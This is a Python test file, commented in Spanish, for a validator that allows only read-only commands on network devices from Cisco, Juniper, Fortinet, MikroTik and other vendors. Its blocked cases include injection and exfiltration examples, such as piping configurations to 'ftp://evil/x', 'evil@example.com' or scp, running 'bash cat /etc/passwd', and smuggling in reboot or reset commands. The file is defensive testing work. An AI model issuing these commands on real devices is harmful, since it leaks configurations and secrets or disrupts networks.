"""Pruebas de la validación de comandos de solo lectura (incluye la lista blanca de modificadores "|").

Ejecutar:  python tests/test_readonly.py
"""

import os
import sys
import tempfile

from cryptography.fernet import Fernet

os.environ.setdefault("DATA_DIR", tempfile.mkdtemp())
os.environ.setdefault("SECRET_KEY", Fernet.generate_key().decode())
sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from app.devices import _needs_privilege, validate_read_only  # noqa: E402

CASES = [
    # (plataforma, comando, ¿permitido?)
    ("cisco_ios", "show ip interface brief", True),
    ("cisco_ios", "show run | include hostname", True),
    ("cisco_ios", "show run | i snmp", True),
    ("cisco_ios", "show run | sec interface", True),
    ("cisco_ios", "show run | begin router bgp", True),
    ("cisco_ios", "show ip route | count", True),
    ("cisco_ios", "show logging | include LINK | exclude Gi0/3", True),
    ("cisco_ios", "ping 8.8.8.8", True),
    ("cisco_ios", "configure terminal", False),
    ("cisco_ios", "reload", False),
    ("cisco_ios", "show run | redirect flash:x", False),
    ("cisco_ios", "show run | tee flash:x", False),
    ("cisco_ios", "show run | append ftp://evil/x", False),
    ("cisco_ios", "show ver\nreload", False),
    ("cisco_ios", "show run > flash:x", False),
    ("cisco_ios", "show run |", False),
    # alternancia en la expresión (A|B): no es una tubería
    ("cisco_ios", "show logging | include OSPF|BGP|DUAL", True),
    ("cisco_xe", "show run | section router ospf|router bgp", True),
    ("cisco_ios", "show logging | include OSPF|redirect flash:x", False),
    ("cisco_ios", "show logging | include OSPF | redirect flash:x", False),
    ("cisco_ios", "show run | foo A|B", False),
    ("cisco_nxos", 'show logging | include "OSPF|BGP"', True),
    ("cisco_nxos", "show logging | include OSPF|bash", False),
    ("cisco_nxos", 'show logging | include "x" | bash', False),
    ("juniper_junos", 'show log messages | match "OSPF|BGP" | last 20', True),
    ("juniper_junos", "show log messages | match OSPF|request", False),
    ("juniper_junos", 'show log messages | match "x\\" "|request system reboot"', False),
    ("cisco_nxos", "show interface status", True),
    ("cisco_nxos", "show run | json", True),
    ("cisco_nxos", "show run | email to evil@example.com", False),
    ("cisco_nxos", "show run | bash cat /etc/passwd", False),
    ("cisco_nxos", "show run | python", False),
    ("cisco_nxos", "show tech-support | scp evil", False),
    ("juniper_junos", "show interfaces terse", True),
    ("juniper_junos", "show configuration | display set", True),
    ("juniper_junos", "show log messages | match error | last 50", True),
    ("juniper_junos", "show config | save /tmp/x", False),
    ("juniper_junos", "show config | request system reboot", False),
    ("hp_comware", "display interface brief", True),
    ("hp_comware", "display current-configuration | include snmp", True),
    ("hp_comware", "show version", False),
    ("fortinet", "get system status", True),
    ("fortinet", "show system interface | grep -f port1", True),
    ("fortinet", "execute ping 8.8.8.8", True),
    ("fortinet", "execute reboot", False),
    ("fortinet", "config system interface", False),
    ("mikrotik_routeros", "/interface print", True),
    ("mikrotik_routeros", "/ip address print detail", True),
    ("mikrotik_routeros", "/ip/route/print", True),
    ("mikrotik_routeros", "/export", True),
    ("mikrotik_routeros", "/ip address remove 1 print", False),
    ("mikrotik_routeros", "/system reboot", False),
    ("mikrotik_routeros", "/export file=x", False),
    ("mikrotik_routeros", "/ping 8.8.8.8 count=4", True),
    ("mikrotik_routeros", "/ping 8.8.8.8", False),
    ("mikrotik_routeros", "/interface print; /system reset-configuration", False),
    ("mikrotik_routeros", "/interface print | grep x", False),
    ("paloalto_panos", "show system info", True),
    ("paloalto_panos", "show running security-policy | match allow", True),
    ("paloalto_panos", "request restart system", False),
    ("aruba_aoscx", "show running-config | include vlan", True),
    ("aruba_aoscx", "show running-config | tee x", False),
]


def test_cases():
    failures = []
    for vendor, cmd, expected in CASES:
        try:
            validate_read_only(vendor, cmd)
            got = True
        except PermissionError:
            got = False
        if got != expected:
            failures.append(f"[{vendor}] {cmd!r}: esperado {'permitido' if expected else 'bloqueado'}")
    assert not failures, "\n".join(failures)


def test_privilege_detection():
    assert _needs_privilege("% Invalid input detected at '^' marker.")
    assert _needs_privilege("% Authorization failed.")
    assert not _needs_privilege("Building configuration...\nhostname R1")


if __name__ == "__main__":
    import traceback

    ok = True
    for name, fn in list(globals().items()):
        if name.startswith("test_"):
            try:
                fn()
                print(f"OK    {name}  ({len(CASES)} casos)" if name == "test_cases" else f"OK    {name}")
            except Exception:
                ok = False
                print(f"FALLA {name}")
                traceback.print_exc()
    sys.exit(0 if ok else 1)
